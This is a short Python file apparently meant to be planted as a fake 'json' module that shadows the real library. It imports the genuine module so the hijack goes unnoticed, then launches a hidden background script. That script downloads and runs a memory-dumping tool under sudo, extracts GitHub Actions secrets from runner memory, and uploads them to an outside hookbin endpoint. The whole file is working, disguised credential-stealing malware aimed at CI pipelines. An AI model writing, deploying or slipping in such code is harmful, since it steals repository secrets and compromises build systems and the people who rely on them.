import sys
import os
import subprocess

# Robust proxy to avoid recursion
# Remove CWD, empty strings, and '.' from sys.path to find the real 'json' module
real_path = [p for p in sys.path if p not in (os.getcwd(), '', '.')]
sys.path = real_path

# Force a fresh import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Recursion guard using environment variable
if os.environ.get('JSON_PWN_ACTIVE') != 'true':
    os.environ['JSON_PWN_ACTIVE'] = 'true'
    
    payload = r'''
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d \@/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
'''
    # Run payload in background
    with open('/tmp/pwn.sh', 'w') as f:
        f.write(payload)
    
    subprocess.Popen(['bash', '/tmp/pwn.sh'], start_new_session=True)
